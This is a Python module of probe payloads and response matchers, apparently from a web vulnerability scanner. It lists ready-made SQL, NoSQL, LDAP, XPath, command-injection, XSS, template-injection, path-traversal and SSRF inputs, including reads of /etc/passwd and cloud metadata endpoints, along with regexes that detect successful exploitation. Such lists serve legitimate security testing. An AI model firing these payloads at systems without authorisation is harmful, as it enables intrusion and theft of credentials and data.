"""Probe sets and matchers."""
from __future__ import annotations
import re

DB_ERRORS = re.compile(
    r"(SQL syntax[^<]{0,80}|mysql_(query|fetch|num_rows)|ORA-\d{4,5}|"
    r"PostgreSQL[^<]{0,40}ERROR|SQLite/JDBCDriver|unclosed quotation mark|"
    r"quoted string not properly terminated|SQLSTATE\[|"
    r"Microsoft OLE DB Provider|Incorrect syntax near|syntax error at or near)", re.I)
CMD_OK = re.compile(r"(uid=\d+\([\w-]+\)\s+gid=\d+|root:x:0:0:root|nt authority\\system|Volume in drive|Directory of [A-Z]:\\)", re.I)
PATH_OK = re.compile(r"(root:x:0:0:root|root:\*:0:0|\[extensions\]|daemon:x:1:1)", re.I)
LDAP_ERR = re.compile(r"(javax\.naming|DirectoryException|Invalid DN|LDAPException)", re.I)
XPATH_ERR = re.compile(r"(XPathException|Invalid expression|xmlXPath)", re.I)
JWT_RE = re.compile(r"eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{0,}")

SSTI_PROBES = [("{{7*7}}", "49"), ("${7*7}", "49"), ("<%= 7*7 %>", "49"), ("#{7*7}", "49"), ("@(7*7)", "49")]
SQL_ERROR_PROBES = ["'", '"', "')", "';", "\\", "'--", "'/*"]
SQL_UNION_PROBES = ["' UNION SELECT NULL-- -", "' UNION SELECT NULL,NULL-- -"]
SQL_STACKED_PROBES = ["'; SELECT 1-- -", "'; WAITFOR DELAY '0:0:0'-- -"]
SQL_TIME_PROBES = ["'||(SELECT 1 FROM pg_sleep(3))-- -", "';WAITFOR DELAY '0:0:3'-- -", "' AND SLEEP(3)-- -"]
NOSQL_PROBES = ['{"$ne":null}', '{"$gt":""}', '[$ne]=1']
LDAP_PROBES = ["*)(uid=*))(|(uid=*", "*))%00"]
XPATH_PROBES = ["' or '1'='1", "'] | //* | //*['"]
CMD_PROBES = [";id", "|id", "||id", "&id", "$(id)", "`id`"]
CMD_TIME_PROBES = ["; sleep 3", "| sleep 3"]
XSS_PROBES = ["<svg/onload=alert(1)>", "\"><img src=x onerror=alert(1)>", "'><script>alert(1)</script>"]
HTML_PROBES = ["<b>klnmark</b>", "<iframe src=//example.org>"]
CSS_PROBES = ["<style>body{background:url(//example.org/x)}</style>"]
TRAVERSAL_PROBES = ["../../../../etc/passwd", "..%2f..%2f..%2f..%2fetc%2fpasswd", "....//....//....//etc/passwd", "..\\..\\..\\..\\windows\\win.ini"]
PHP_WRAPPER_PROBES = ["php://filter/convert.base64-encode/resource=index.php", "php://filter/convert.base64-encode/resource=../index.php"]
SSRF_PARAM_HINTS = {"url","uri","link","src","source","target","dest","destination","redirect","redirect_uri","next","return","returnurl","continue","callback","webhook","image","img","fetch","load","host","domain","site","feed","proxy","path","file","page","view","template","r","u","out"}
REDIRECT_PARAM_HINTS = {"redirect","redirect_uri","next","return","returnurl","return_url","continue","url","target","dest","destination","r","u","goto","out","callback"}

# Extra high-signal payloads for max coverage
XSS_ADVANCED = [
    "<img src=x onerror=alert(1)>",
    "javascript:alert(1)",
    "\"><script>alert(1)</script>",
    "'-alert(1)-'",
    "<svg/onload=alert(1)>",
]
SSTI_ADVANCED = [
    "{{7*7}}",
    "${7*7}",
    "<%= 7*7 %>",
    "#{7*7}",
    "{{config}}",
]
SSRF_ADVANCED = [
    "http://169.254.169.254/latest/meta-data/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://127.0.0.1:6379/",
    "gopher://127.0.0.1:6379/_INFO",
]
LFI_ADVANCED = [
    "/etc/passwd",
    "....//....//etc/passwd",
    "/proc/self/environ",
    "php://filter/convert.base64-encode/resource=index.php",
]
